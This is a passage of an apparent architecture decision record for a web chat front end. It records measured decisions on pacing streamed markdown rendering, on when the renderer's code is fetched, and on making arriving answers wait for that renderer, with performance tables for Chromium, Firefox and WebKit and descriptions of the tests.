While a model's answer arrived, `Words` in `components/chat/message.tsx` gave the renderer the whole text of the piece that was arriving, at every piece that came in: the chat library publishes its messages at each event of the stream. So the page drew the arriving answer at every frame it painted: 57 to 60 times a second in Chromium and WebKit. In Firefox, whose frames were 8.3 ms there, that was 110 times a second for the 1,500 words of the table below, and at each of the 29 frames a second it still painted for the block of code. Each of those draws the piece's whole markdown again, and most of them no reader can tell apart.

Measured on production builds of `9d6539a` in a scratch stack, in a window of 1440×900, in Chromium 158, Firefox 159 and WebKit 27.2, with an answer's words let through one at a time by a pacing proxy. "A quarter of the speed" is Chromium with its CPU slowed four times.

| | Chromium | Chromium at a quarter of the speed | Firefox | WebKit |
|---|---|---|---|---|
| One block of code of 1,500 lines (71,530 characters) at 300 words a second, 36.8 s: frames a second | 57 | 26 | 29 | 59 |
| The same: frames longer than 50 ms | 0 | 234 | 189 | 1 |
| The same: share of the time the page's main thread was busy | 95 % | 99 % | not measurable | not measurable |
| The same: time in the page's scripts | 29.5 s | 27.1 s | | |
| 1,500 words with headings, lists, code and tables at 150 words a second, in a conversation of 600 messages, 10.7 s: main thread busy | 37 % | 99 % | (118 frames a second) | (60 frames a second) |
| 12,000 such words as fast as the stack delivers, 4.2 to 4.4 s: frames a second, and frames over 50 ms | not run | 18, 32 | 36, 1 | not run |
| One table of 200 rows at 300 words a second, 13.6 s: frames a second, and frames over 50 ms | not run | 29, 71 | not run | not run |

Typing into the box while the block of code arrived, at a quarter of the speed, a character was on the page after 20 ms (the median), and 65 ms at the most.

#### Options considered

The first five were built in throwaways, and measured as above:

1. **The chat library's own `throttle: 50`, as it is** (`useChat({ throttle: 50 })`). `@ai-sdk/react` 4.0.170 wraps the callback that publishes the messages in `throttleit` 2.1.0. The status and the error are not held back, and a change of status publishes the messages as they are.
    - Con: four component tests fail, and each shows the page for up to 50 ms with messages older than what the page knows beside them, because the page's own `setMessages`, after a conversation is read again (`resync`), goes through the same callback that is held back. In `chat-app.test.tsx`, "explains a model's failure, and tries again when asked": the failure's notice beside the empty answer it replaced, two articles where one is expected; "goes back into the box, with the reason": a refused question in the box and still on the page. In `newest-first.test.tsx`, "holds nothing back once it is gone when it is read again": a conversation that is gone still on the page. In `usage.test.tsx`, "is offered at the limit, and answers from then on".
    - Con: `throttleit` reads `Date.now()` with no care for a clock that goes backwards. After a clock set back, every change of the messages that comes without a change of status waits until the clock has caught up.
2. **The library's throttle only while an answer streams** (`throttle: streaming ? 50 : undefined`, with a state that follows the status).
    - Pro: all 393 component tests pass. The block of code kept Chromium's main thread busy 31 % of the time; at a quarter of the speed 43 frames a second, and 122 frames over 50 ms; Firefox drew 109 frames a second, 1 of them over 50 ms. Over the 1,500 words in 600 messages the page's scripts took 0.94 s, where they took 2.0 s before, and 1.9 s at a quarter of the speed, where they took 4.1 s, with the main thread busy 47 % of the time there.
    - Con: it rests on how that version's hook happens to subscribe again, and read the messages anew, when the option changes, which nothing documents. And a clock set back while an answer streams stops the answer's text until it ends.
3. **A pacing of our own on the text handed to the renderer, the wait counted from the moment a piece was handed on.**
    - Pro: the block of code kept Chromium busy 35 % of the time; Firefox drew 108 frames a second, 2 of them over 50 ms.
    - Con: once a draw takes 50 ms itself, the page draws back to back. At a quarter of the speed, in three runs: 46 to 48 frames a second for the block of code, with 43, 57 and 85 frames over 50 ms; and 39 to 41 frames a second for the table, with 50 to 59 over 50 ms and the main thread busy 83 to 86 % of the time.
4. **The same, the wait counted from when the piece was on the page.**
    - Pro: as the third at full speed and in Firefox: in a throwaway the block of code kept Chromium busy 32 % of the time, and Firefox drew 111 frames a second, 2 of them over 50 ms. At a quarter of the speed, on the final build (under "Measured" below): 45 to 52 frames a second for the block of code, with 5 to 44 frames over 50 ms in four runs; and 51 to 52 frames a second for the table, with 8 to 16 over 50 ms and the main thread busy 60 to 66 % of the time.
    - Con: the list of messages is still rendered at each piece, which the library's throttle saves.
5. **React's `useDeferredValue` on the text, alone.**
    - Pro: at a quarter of the speed its frames are short, since React draws a deferred value in slices: 51 frames a second, 34 over 50 ms; the 12,000 words 52 frames a second.
    - Con: it saves no work. The block of code kept Chromium's main thread 95 % busy, as before. At a quarter of the speed the 12,000 words were drawn only 7.6 times a second. And Firefox stayed at 39 frames a second, with 69 frames over 50 ms, where the fourth reaches 111.
6. **Keeping the objects of the messages that didn't change when a conversation is read again,** where `resync` makes every message a new object.
    - Con: not needed. Measured on the code before this revision, in a conversation of 600 messages: at Stop no frame over 16.8 ms in Chromium, one of 67 ms at a quarter of the speed, and 20 to 25 ms in WebKit; at each look for an answer that is written elsewhere, every second and a half, no frame over 16.8 ms in Chromium at either speed, and 20 to 23 ms in WebKit. The library's component is memoized on its text, so a message made anew with the same text draws no markdown again.

#### Decision

The fourth. **While an answer arrives, the text handed to the renderer changes at most every 50 ms, counted from when the text before it was on the page, and it is whole in the very render in which the answer ends. Nothing else on the page is slowed.**

- **One hook, `usePaced(text, arriving)`,** in `components/chat/paced.ts`, with `DRAWN_EVERY_MS = 50`:
    - text that isn't arriving is handed on as it is, in the same render, whatever was handed on before. It is then what was last handed on: should it arrive again, it goes on from there;
    - while the text arrives, the hook hands on what it handed on last. The text the component starts with counts as the first. A newer text is handed on once 50 ms have passed since what was last handed on was on the page: the moment is noted in an effect that runs when what was handed on changed, after React committed it, and not when it was handed on. So a draw that takes long doesn't use up the wait, and a slow device is never drawing back to back;
    - the newest text is handed on then, never those that arrived in between;
    - when the text stops arriving, it is handed on whole in that same render: not after a timer, and not an effect later;
    - only an earlier state of the same text is ever handed on in its place. When what was last handed on isn't the beginning of the text now, the text is handed on as it is, at once;
    - the time is read with `Date.now()`, as `untilStill` in `components/chat/follow.ts` reads it, so a test sets it (`tests/clock.ts`). A clock that went backwards holds nothing back;
    - while the wait isn't over, a timer looks again when it would be. It is cleared when a newer text comes, when the text stops arriving and when the component leaves the page, and none runs while nothing waits. When the wait is already over, the text is handed on from the effect itself, not by a timer of 0 ms: one set anew at each piece could be put off for as long as pieces keep coming.
- **`Words` in `message.tsx` uses it,** and what it gives goes to the renderer, to `AsWrittenOnError` and to `AsWritten` alike. So an answer's reasoning, which `Reasoning` draws through `Words`, is paced too. A question doesn't go through `Words`, and isn't.
- **Nothing else changes.** The chat library's messages, which message is being written, the status, the notices and the list of conversations are what they were, at every piece. No `throttle` on `useChat`, and no `useDeferredValue`. `Message` stays memoized.

**Why:** the library's throttle as it is holds back the page's own changes of its messages, and shows the page with older messages beside newer ones. Switched on only while an answer streams, it rests on behaviour that nothing documents, and a clock set back stops the answer. Of the two pacings, the one counted from the hand-on draws back to back once a draw takes 50 ms, which is what a slow device does: at a quarter of the speed it left 43 to 85 frames over 50 ms for the block of code where the one counted from the page left 5 to 44, and 50 to 59 for the table where the other left 8 to 16. `useDeferredValue` makes the frames short in Chromium and saves no work, and Firefox stays at a third of the frames. The fourth touches nothing but the text the renderer is given, was the best of them on a slow device, and as good as any in Firefox.

**Tests:**

- in the hook's tests (`components/chat/paced.test.tsx`), with a small page of the test's own that notes each text the hook handed on once React had put it on the page, with whether it was arriving, and the test's clock:
    - text that isn't arriving is handed on as it is, at once, also after it changed;
    - the text the page starts with is handed on at once; while the clock stands still, nothing newer, also after more than 50 ms of real time; once it has moved on, the newest, and none of those in between; 50 ms by the clock, and not 49;
    - the wait counts from when the text before was on the page: a page that moves the clock 30 ms while it puts a text on the page puts the next one off by as much. That one fails when the moment is noted when a text is handed on;
    - a clock that went backwards holds nothing back, before a newer text comes and while one waits;
    - a text that stops arriving is whole in that very render, never on the page with the older text once it no longer arrives, and goes on from there should it arrive again;
    - a text that doesn't begin with what was last handed on is handed on as it is, at once;
    - with the timers counted, none runs while nothing waits, one alone after a newer text came, the one before it cleared, and none once the text stops arriving or the page is left;
    - those in which effects matter, under React's StrictMode too;
- in the page's component tests (the same file), with a stand-in for the code that draws markdown that notes each text it drew once React had put it on the page, with its `writing` and whether the box could send, and a recorded turn sent piece by piece at the test's command (`sentByHand` in `tests/fake-api.ts`):
    - while the clock stands still, an answer is drawn from its first piece and from none of the later ones; once the clock has moved on, from its newest; and whole, with `writing` false, in the render in which the box can send again;
    - its reasoning is drawn at the same pace, and whole once the answer's words begin;
    - stopped while a piece of it is held back, it ends with what the server kept, as before;
- in the tests of an answer that is shown as written (`components/chat/as-written.test.tsx`), with the clock standing still: an answer whose markdown can't be drawn, and one that arrives while the code that draws markdown can't be had, show their first words, nothing newer however long, the newest once the clock has moved on, and the whole answer at its end. Without them `Words` could hand those two the text as it arrives, and no test would say so;
- end to end, in a real browser (`e2e/paced.spec.ts`): an answer of 300 words at 200 words a second, the length of its text noted from inside the page at each frame. Between its first change and its last, it changed at most `Math.ceil(elapsed / 50) + 3` times: each drawing at least 50 ms after the one before, the frame that shows one a frame late at the most, and one more for the whole answer at its end. And at least five times, the control that it came in pieces and was not drawn only at its end. In the end the whole answer is there. No assertion says how long a frame took.

No test that was there changed what it asserts. `as-written.test.tsx` sends its turns with the shared `sentByHand` now, in place of one of its own.

#### Measured

On a production build of this change, in the same stack, window and browsers, with the same answers. Two runs each, and four at a quarter of the speed for the block of code and the table, which vary most from run to run:

| | Chromium | Chromium at a quarter of the speed | Firefox | WebKit |
|---|---|---|---|---|
| The block of code: frames a second | 60 | 45 to 52 | 108 to 109 | 60 |
| The same: frames longer than 50 ms | 0 | 5, 12, 15 and 44 | 2 and 5 | 0 and 1 |
| The same: share of the time the page's main thread was busy | 32 to 36 % | 85 to 89 % | not measurable | not measurable |
| The same: time in the page's scripts | 8.2 to 8.8 s | 22.2 to 22.6 s | | |
| The same: times a second the answer's text changed on the page | 18 | 13 to 14 | 17 | 18 |
| The 1,500 words in a conversation of 600 messages: main thread busy | 24 to 25 % | 66 to 68 % | (118 frames a second) | (60 frames a second) |
| The 12,000 words: frames a second, and frames over 50 ms | not run | 28 to 34, 15 to 23 | 114, 0 | not run |
| The table of 200 rows: frames a second, and frames over 50 ms | not run | 51 to 52, 8 to 16 | not run | not run |

Each answer was as long on the page in the end as before, and ended when its stream did.

- **The two pacings again, back to back,** at a quarter of the speed, two runs each, since that case varies: counted from the hand-on, 43 and 57 frames over 50 ms for the block of code, and 58 and 59 for the table; counted from the page, as built, 5 and 12, and 16 and 11.
- **Typing meanwhile,** at a quarter of the speed, while the block of code arrived: a character was on the page after 11 ms (the median), and 55 ms at the most, where it took 20 and 65. While the 1,500 words arrived, 9 to 12 ms at either speed, as before.
- **Stop,** in a conversation of 600 messages: the box could send again 34 ms after the click in Chromium, 67 ms at a quarter of the speed, and 9 ms in Firefox and in WebKit, where it took 27, 60, 6 and 14 ms. The frames after it were as before: none over 17 ms in Chromium, one of 67 ms at a quarter of the speed, none over 27 ms in WebKit.
- **A reader's own scroll.** A wheel turned up at a random moment, while 600 words arrived at 100 words a second, was kept 8 of 8 times in each of the three browsers: the reader stayed where the wheel took them, and was offered "Go to the newest message". Before, 6 of 6 in Firefox and in WebKit.
- **With the real model,** on the maintainer's own stack (Qwen 3.5 4B through Ollama), a function with an explanation of it, asked in each of the three browsers: the answer's text changed 18 to 19 times a second while it arrived, it ended whole with its code coloured, and the page reported no error.

#### Consequences

- **The list of messages is still rendered at each piece.** That is cheap, since `Message` is memoized, but not nothing: with 600 messages, the page's scripts took 1.4 to 1.5 s over the 1,500 words, where they took 2.0 s before and the library's throttle left 0.94 s.
- **A word is on the page later than it was:** up to 50 ms after the text before it was drawn, and then for as long as its own drawing takes. An answer grows about twenty times a second at the most, instead of at every frame, and less often where a drawing takes long.
- **A component test that sets the clock, and reads an answer while it arrives, sees the text its words began with, and more only once it moves the clock on.** That is the answer's first piece when the events before it and that piece reach the page together, as they do when a test sends them at once; sent apart, the words begin with nothing. Timers run as ever there (`tests/clock.ts`), and the clock stands still.
- **Not this revision's, and not the page's work:** in Firefox, with a conversation of 600 messages on the page, one frame of 122 to 151 ms comes about four to six seconds after the conversation is whole on the page, in every run, also when the page does nothing at all, as in a run with the conversation open and nothing going on. The page does no work at that moment. What it is inside Firefox was not established. And in WebKit the frame in which the answer with the block of code ended took 187 to 243 ms in five of seven runs, before this change and with it; what in it takes the time was not looked for.

#### Why now, and not at the start

The page was first measured with long answers in the performance runs of 2026-11-20. This is the second half of what they showed about long conversations and long answers, the first being [ADR 0015](0015-the-web-chat-calls-the-api-from-the-browser.md)'s revision "a long conversation opens newest first".

### 2026-11-22: the renderer is fetched once the list of conversations is on the page

#### Context

Since the revision "the renderer is fetched ahead, and a stored answer waits for it", `ChatApp` (`components/chat/chat-app.tsx`) asked for the renderer as soon as the page knew whose session it has. The list of conversations is asked for at the same moment. On a fast connection the renderer's code arrived about ten milliseconds after the list's answer, and its evaluation, one task of 111 to 122 ms at a quarter of the CPU's speed, ran before the frame with the list's rows was painted.

Measured on 2026-11-22 in Chromium, in a wide window, on localhost, for a guest with 40 conversations, with the CPU at a quarter of its speed. Seven visits each, the builds swapped back to back, and each build first checked to wait for the list, or not, with the list's answer held back at a route; medians, the range in brackets.

A first visit, with nothing in the browser's cache:

| When the renderer is asked for | The list's first row is on the page after |
|---|---|
| At the first answer, before it was fetched ahead (`b63af23`) | 399 ms (390 to 442) |
| Once the page knows whose session it has (`4e77c01`) | 542 ms (502 to 746) |
| In the effect that runs once the list was read, with no frame awaited (a throwaway) | 422 ms (414 to 598) |
| Once the list was read and the frame that shows it has been painted (as built), two rounds | 417 ms (406 to 435) and 421 ms (412 to 455) |

A returning visitor, with the app's files in the browser's cache:

| When the renderer is asked for | The list's first row is on the page after |
|---|---|
| Once the page knows whose session it has (`4e77c01`) | 246 ms (231 to 251) |
| In the effect that runs once the list was read, with no frame awaited (a throwaway) | 196 ms (184 to 248): four visits at 184 to 196 ms, three at 215 to 248 ms |
| Once the list was read and the frame that shows it has been painted (as built) | 185 ms (169 to 204) |

On a first visit the code takes some 40 ms to arrive, and the rows were painted by then with or without the frame awaited. From the cache it is there two milliseconds after it was asked for: as built it was asked for 10 to 17 ms after the row was on the page, in each of the seven visits; with no frame awaited, which of the two came first differed from visit to visit.

At the CPU's full speed, on a first visit: 109, 119, 113 and 116 ms for the four, and no long task.

An earlier round of the same day, in which the first two rows read 391 and 532 ms, tried `requestIdleCallback` in place of a rule: 422 ms (398 to 428).

#### Options considered

1. **Once the session is known, as it was.**
    - Con: the list's first row 143 ms later on a first visit than before the renderer was fetched ahead, and 61 ms later for a returning visitor than as built.
2. **In the effect that runs once the list was read.**
    - Pro: on a first visit as good as the third.
    - Con: the order is left to how long the code takes to arrive. From the browser's cache that is two milliseconds, and in three of seven visits the rows came 20 to 60 ms late.
3. **Once the list was read and the frame that shows it has been painted.** A frame's callback (`requestAnimationFrame`) runs before that frame is painted, and a task begun from it runs after.
    - Pro: the order holds by the rule itself, whatever the connection and the cache: the code is asked for after the rows are on the page.
    - Con: the renderer is here later: on a first visit at a quarter of the CPU's speed its code was in at 453 ms, where it was in at 390 ms with no frame awaited. And a page that paints no frames doesn't ask ahead (below).
4. **When the browser is idle, with `requestIdleCallback`.**
    - Con: no better, and WebKit 27.2 doesn't have it: `typeof requestIdleCallback` is "undefined" there, and "function" in Chromium 158 and Firefox 159. One rule for every browser was wanted.

#### Decision

The third. **The page asks for the renderer once it knows whose session it has, the list of conversations has been read for the first time, or could not be, and the frame that shows that has been painted.**

- **In `ChatApp`:** an effect waits until the page knows whose session it has, and the list has items or an error (`list.items !== null || list.error !== null`, from `useConversations` in `lib/chat/list.ts`). It then calls `fetchRenderer` after the next paint, and calls that off when it is undone.
- **After the next paint** is a function of its own, `afterPaint` in `lib/after-paint.ts`: `requestAnimationFrame`, and in its callback a `setTimeout(…, 0)` that calls what it was given. It hands back a function that cancels both.
- **A list that can't be read** doesn't leave the page without the renderer.
- **Unchanged: whatever needs the renderer before that asks for it at once,** through `useRenderer` in `message.tsx`: an answer on the page, and a stored conversation that waits for it. That path waits for no frame. So a stored conversation opened by its address asks for the renderer as it did, side by side with the conversation, and still waits `RENDERER_WAIT_MS` for it at the most.
- **New: the first letter of a question asks for it too** (the box's change, in `components/chat/chat.tsx`). Nothing keeps a question from being written and asked while the list is still read, and a list's request can take long or never answer. An answer's words ask for the renderer only once they are on the page, so without this the first words of such an answer were shown as they were written until the code had come: what the revision "the renderer is fetched ahead" was made to end. The review of this change found it by reading, and a probe then showed it in Chromium, in six visits of six. Asking when the question is sent was tried first and is too late for a model that begins at once: Firefox still showed the first words as written (below).

**Tests:**

- in the page's component tests (`components/chat/renderer.test.tsx`), each from modules loaded anew: the renderer is not asked for before the session is known; nor while the list's first reading is on its way, although the session is known and the box is there; nor after the list has arrived until a frame has come, with the frames in the test's hands (`holdFrames` in `tests/frames.ts`); it is asked for when the list can't be read; it is asked for at the first letter of a question written while the list is still on its way, before anything is sent, and that question's answer is then never seen as written; and an answer on the page before any of that asks for it at once, with no frame coming. The test "is fetched once the page knows whose session it has, and not before" was changed on purpose: it is "is not fetched before the page knows whose session it has" now, and what comes after the session is held by the tests that follow it;
- in the tests of `afterPaint` (`lib/after-paint.test.ts`): nothing is called before the next frame, nor in the frame's callback; it is called once, in the task after it; and nothing is called once it is called off, before the frame or between the frame and that task;
- end to end, in a real browser (`e2e/renderer.spec.ts`): on a first visit, with the list held back at a route, no script that the document doesn't name is asked for in the half second after the box is there; once the list has come, one is. It failed on the code before this revision.

#### Measured

On the code as built, in Playwright's Chromium 158, Firefox 159 and WebKit 27.2, with every change of an answer watched from inside the page:

- **A stored conversation opened by its address,** three visits a browser: never shown as written. Its answers were on the page after 220 to 309 ms in Chromium, 230 to 252 in Firefox and 245 to 254 in WebKit, where the code before this revision took 216 to 231, 228 to 241 and 241 to 253 ms: that path was not changed. On the slow phone of [ADR 0015](0015-the-web-chat-calls-the-api-from-the-browser.md)'s revision of 2026-11-22, in Chromium, after 3.66 s, where it took 3.85 s.
- **The first answer of a visit,** once a browser: never shown as written.
- **A question written while the list never answers,** its first letters typed over a third of a second, four visits a browser, and three in Chromium at a quarter of the CPU's speed: never shown as written, in 15 visits of 15. Before the first letter asked for the renderer, the same probe saw the answer as written in Chromium in six visits of six.
- **The same question pasted and sent in the same instant,** with the test model, which begins its answer within some tens of milliseconds: never shown as written in Chromium and WebKit, four visits each; in Firefox the answer's first words were seen as written once, in three visits of four. The code came later than the words there.

#### Consequences

- **The renderer's download begins later,** by the list's reading and a frame. An answer that arrives before the renderer is here is shown as written until it is, as before.
- **One case is worse than it was:** while the list of conversations has not answered, a question that is pasted and sent in one instant, to a model that begins at once, can show its first words as written for a frame, as measured in Firefox. Before this revision the renderer was asked for when the session was known, and was here by then. Someone who writes a question, or takes a moment between pasting and sending, doesn't see it. What would end it for good is an arriving answer that waits for the renderer as a stored one does, a step of its own.
- **A page that isn't shown, as in a tab in the background, paints no frames,** and asks for the renderer only once it is shown, unless something on it needs the renderer before.
- **A component test that holds the frames** decides when the renderer is asked for ahead; one that doesn't gets the simulated browser's own frames, and the renderer a frame after the list.

**What no longer holds:** in the revision "the renderer is fetched ahead, and a stored answer waits for it", that `ChatApp` asks for the renderer as soon as the page knows whose session it has. The rest of it stands.

#### Why now, and not at the start

The revision that fetched the renderer ahead measured the largest paint, the time the page's scripts kept it busy and the first answer, not when the list's rows were on the page. A performance run after the steps of that week compared the page's first visit with the build before them, back to back, and found the rows later than before.

### 2026-11-22: an answer that arrives waits for the renderer too

#### Context

The revision "the renderer is fetched ahead, and a stored answer waits for it" held a stored conversation until the renderer was here, three seconds at the most after the API had answered, and left an answer that arrives while the renderer is on its way as it was: shown as written, to become markdown once the renderer is here, since "words are worth more than a blank". The revision "the renderer is fetched once the list of conversations is on the page" asks for the renderer ahead only once the list has been read and the frame that shows it painted, and at once at the first letter typed into the box. So an answer can arrive while the renderer is still on its way, and that revision named the case it left: a question pasted and sent in one instant, to a model that begins at once, while the list has not answered. "What would end it for good is an arriving answer that waits for the renderer as a stored one does, a step of its own." This is that step.

In `components/chat/message.tsx`, `Words` showed an answer's text as written (`AsWritten`) until the renderer was here, and was what asked for it: an answer asked for the renderer once its first words were on the page. `StoredChat` in `components/chat/chat-app.tsx` held a stored conversation by a wait of its own (`useWaitedOut(held, RENDERER_WAIT_MS)`).

Measured on 2026-11-22, in Playwright 1.65 with Chromium 158, Firefox 159 and WebKit 27.2, on a scratch stack with the test model, which begins its answer within some tens of milliseconds and writes it at full speed; the list of conversations held back at a route for good, so the page has not asked for the renderer ahead; every change of the answer watched from inside the page:

- **The code as pushed (`ebd83e8`).** A question pasted and sent in the same instant: Firefox showed the answer's first words as written in 3 visits of 6 (3 of 4 in an earlier round), Chromium and WebKit in 0 of 4 each. On an emulated slow connection (Chromium, 150 ms latency, 1.6 Mbit/s), the question's first letters typed over a third of a second: the answer was on the page as written from 0.21 to 0.23 s after it was sent until the renderer was here at 1.08 to 1.09 s, in 3 visits of 3.

#### Options considered

The second and the third were built in throwaways, and measured the same way (under "Measured"):

1. **As it was: an arriving answer is shown as written until the renderer is here.**
    - Pro: its words are on the page as soon as they come.
    - Con: the swap that the revision of 2026-11-21 was made to end, whenever the renderer is on its way: in Firefox in 3 visits of 6 for a question pasted and sent at once, and on the slow connection for most of a second.
2. **Hold only an answer that was still arriving when it came onto the page** (`writing` true at its first render).
    - Pro: pasted and sent at once, never as written.
    - Con: on the slow connection it held nothing: there the answer comes in one piece, and is complete at its first render. Whether an answer is arriving says nothing of whether the renderer is here.
3. **A wait of its own for each answer, beside the stored conversation's.**
    - Pro: never as written, on the slow connection or pasted and sent at once.
    - Con: the waits add up. With the renderer's code slow to come, a stored conversation waits its three seconds, and then each of its answers three more: the component test "a conversation opened by its address > is shown as written when the code is slow to come, and as markdown once it is here" (`renderer.test.tsx`) fails, the one of 418 that does. And an answer asked later waits three seconds again, for a download that has already stalled.
4. **One wait for the page, shared by a stored conversation and every answer.**

#### Decision

The fourth. **While the renderer is on its way, none of an answer's words is on the page, whether the answer is still arriving or already complete, and the page waits for the renderer once, three seconds at the most.**

- **The rule is one hook,** `useWaitsForRenderer(words)` in `message.tsx`: words to show wait while nobody has asked for the renderer or it is being fetched, until the page's wait is over. When the renderer can't be had, nothing waits, and words are shown as written at once, as before.
- **The answer** is the answer's half of `Message`, a component of its own now (`Answer`), with hooks. While its words wait it shows none of its parts, neither the reasoning nor the words, and in their place what it shows before its first word: "Waiting for the model…" (`Waiting`), once, also when it has both a reasoning and words. Then all of its parts are shown together: as markdown from their first render once the renderer is here, an arriving one with the text it has by then and at the pace it is drawn at (`usePaced`); or as written once the wait is over. `Message` stays memoized, and is given nothing new.
- **An answer asks for the renderer as soon as it is on the page,** before its first word: the hook asks through `useRenderer`. The other ways of asking are as they were: ahead once the list's frame is painted, the box's first letter, and a stored conversation.
- **One wait for the page,** kept in `message.tsx` beside the renderer's state, for as long as the page is open:
    - it begins at the first moment that something on the page has words to show and no renderer: an answer's first words, a reasoning's too, or a stored conversation the page has read. `StoredChat` asks the same hook, in place of a wait of its own. It is begun from an effect, and only once a page, so React's StrictMode, which runs an effect twice, begins it once;
    - it is counted by the clock, `Date.now()`, which it looks at every second at the most (`CLOCK_LOOK_MS`), as the stored conversation's wait was;
    - after `RENDERER_WAIT_MS`, 3000 ms, it is over for everything that waits: the store tells every component that reads it, also when what began the wait has left the page. From then on nothing on the page waits for the renderer: a later answer, or a stored conversation opened then, is shown as written at once;
    - once the renderer is here, everything is markdown, as before. Its timer is cleared once the renderer's fetch is over, however it went.
- **`RENDERER_WAIT_MS` moved to `message.tsx`** with the wait, and `chat-app.tsx` names it too, as a re-export: the stored conversation's tests read it there.
- **Unchanged:** a question is shown as it was typed; `AsWrittenOnError`, the pacing, the reasoning's fold, Stop and the notices are as they were; and a stored conversation behaves as before, its tests unchanged.

**Why:** the first keeps the swap. The second looks at the wrong thing, and misses the answer that arrives whole, which is the slow connection's. The third makes the page wait more than once for one download, and a stored conversation's answers twice. One wait keeps the rule of the revision of 2026-11-21, that a download that stalls must not hide what the page already has, for the page as a whole.

**Tests:**

- in the page's component tests (`components/chat/renderer.test.tsx`), each from modules loaded anew, with the renderer's code held back until the test lets it arrive:
    - an answer whose words arrive while the code is held back says "Waiting for the model…" once, for its reasoning and its words, and none of its words is ever on the page; once the code arrives, its words are markdown, with what it has by then while it still arrives, and never as written;
    - the same for an answer that is complete at its first render. The request for its turn fails before any of its events arrive, and the page reads the conversation again, which holds the whole answer by then: the chat library never held that answer before, and nothing is being written once the request has failed, so `writing` is false from the answer's first render. A rule that looks at `writing` fails here;
    - the page's wait: an answer's reasoning arrives, the clock moves two seconds on, its words arrive and the answer ends, and it still waits once the page has looked at the clock again; at three seconds after the reasoning its reasoning and its words are shown as written, together at every change of the page. A second answer is then shown as written at once, the clock standing still, and the first is markdown once the code arrives;
    - the wait is counted from an answer's first words, not from when the answer came onto the page: a model takes four seconds to begin, the answer saying "Waiting for the model…" meanwhile, and when its reasoning then arrives the answer still waits, for three seconds more;
    - a stored conversation shares the wait: opened from the list two seconds into an answer's wait, it is shown, as written, one second later and not three; and opened anew once the wait is over, with the clock standing still, it is there at once;
    - two answers that both wait are both shown when the wait is over;
    - a fetch of the code that fails while an answer waits shows it as written at once, the clock standing still, and a later answer the same;
    - an answer that has no words yet asks for the code, with no frame coming;
    - under React's StrictMode: an answer waits, its conversation leaves the page, a second later an answer in a new conversation waits too, and three seconds after the first answer's words the second is shown, so the wait was neither lost, nor begun again, nor counted twice; nothing is written to the console as an error or a warning meanwhile;
    - the tests of a conversation opened by its address pass unchanged;
- end to end, in a real browser (`e2e/renderer.spec.ts`): every script of the app's that the document doesn't name is held at a gate, the renderer's code among them. A question is asked, which the test model echoes at once, and its answer ends while the gate is closed: it says "Waiting for the model…", and none of the question's words was ever in it. The gate is opened well within three seconds, and the heading and the words in bold are there, its marks never. It failed on the code before this revision, which showed the answer as written while the gate was closed.

#### Measured

With the two throwaways, before this was built, in the same browsers and stack, and the same way:

- **A first throwaway, which held only an answer that was still arriving when it came onto the page** (`writing` true at its first render): pasted and sent at once, never as written in 18 visits of 18. But on the slow connection it held nothing, 3 visits of 3: there the answer comes in one piece and is complete at its first render (`writing` false).
- **A second throwaway, the rule above without the shared wait:** on the slow connection never as written, the words first shown, as markdown, at 1.08 to 1.10 s (3 of 3); pasted and sent at once never as written in 15 visits of 15, five a browser, the words shown 75 to 97 ms after sending; with the renderer's code held back five seconds: "Waiting for the model…", then the words as written at 3.05 to 3.06 s and as markdown at 4.75 to 4.77 s, once in each browser; with the renderer's code refused: as written at once (49 to 94 ms). The web suite against it: 417 of 418 pass, and "a conversation opened by its address > is shown as written when the code is slow to come, and as markdown once it is here" (renderer.test.tsx) fails, because the stored conversation's own three seconds and then each answer's three seconds add up. Hence one wait for the page.

The code as built, in the same browsers and stack, and the same way:

- **A question pasted and sent in the same instant:** never as written, in 15 visits of 15, five a browser; the words were on the page 80 to 93 ms after sending.
- **A question whose first letters are typed over a third of a second:** never as written, in 9 visits of 9, three a browser.
- **On the slow connection, in Chromium:** never as written, 3 visits of 3; the answer said "Waiting for the model…" until its words came, as markdown, at 1.08 to 1.10 s.
- **The renderer's code held back five seconds:** the words as written at 3.05 to 3.08 s, and as markdown at 4.74 to 4.75 s, once in each browser.
- **The renderer's code refused:** as written at once, at 54 to 59 ms, once in each browser.
- **A stored conversation opened by its address, and the first answer of a visit,** with nothing held back: never as written, in the three browsers.
- **What it costs where the renderer is here,** in Chromium, the code before and the code as built swapped back to back, two rounds: while an answer of 1,500 words arrives at 150 words a second the page's scripts ran for 875 and 928 ms before and 813 and 1,043 ms as built, at a quarter of the CPU's speed for 2,130 and 2,196 ms before and 2,334 and 2,101 ms as built, with no frame longer than 34 ms either way; a conversation of 300 exchanges opened from the list was all on the page after 952 and 900 ms before and 753 and 852 ms as built. Nothing that the two rounds tell apart.

#### Consequences

- **With the renderer's code slow to come, an answer's first words are on the page later than they were:** up to three seconds later, where they were shown as written at once. On the slow connection of the measurements they came at 1.08 to 1.10 s, as markdown, where they were there as written from 0.21 to 0.23 s.
- **"Waiting for the model…" is also said while the page waits for its own code,** and by an answer that is complete, or that was stopped or broke off after some words: for up to three seconds such an answer says it beside the notice of what happened to it. A screen reader hears it as before an answer's first word: it is a `role="status"`.
- **The page waits once.** After three seconds of a download that stalls, whatever waited is shown as written, and so is everything after it, until the code comes, as before; nothing on that page waits for it again.
- **A stored conversation shares that wait.** One read while an answer's wait is running waits for what is left of it, and one read after the wait is over is shown as written at once, where each stored conversation had three seconds of its own.
- **A component test that shows an answer before its file has loaded the renderer's code** sees "Waiting for the model…" until the code is in, where it saw the words as written: about half a second in the full run of the page's tests, within the three seconds a component test waits for something to appear (`tests/setup.ts`).
- **The case the revision before this one called worse is ended:** a question pasted and sent in one instant, to a model that begins at once, while the list of conversations has not answered, no longer shows its first words as written: 0 visits of 15 as built, where Firefox showed them in 3 of 6.

**What no longer holds:**

- in the revision "the renderer is fetched ahead, and a stored answer waits for it", under "Decision": that an answer that arrives while the renderer is on its way is shown as written, and becomes markdown when the renderer is here ("Words are worth more than a blank"); and that a stored conversation waits three seconds after the API has answered, which holds now only when nothing else on the page began the page's wait before;
- in the revision "an answer that can't be drawn is shown as written": that the text as written is what the reader sees while the renderer is on its way. Now it is what they see once the page's wait is over;
- in the revision "the renderer is fetched once the list of conversations is on the page", under "Consequences": that an answer that arrives before the renderer is here is shown as written until it is, and "One case is worse than it was", which this ends.

#### Why now, and not at the start

The revision of 2026-11-21 kept an arriving answer as it was because the renderer, asked for as soon as the session was known, was nearly always here before an answer. Since the revision before this one, it is asked for later, and the measurements above found answers that came first.

### 2026-11-24: a block of code has its real height from the first

#### Context

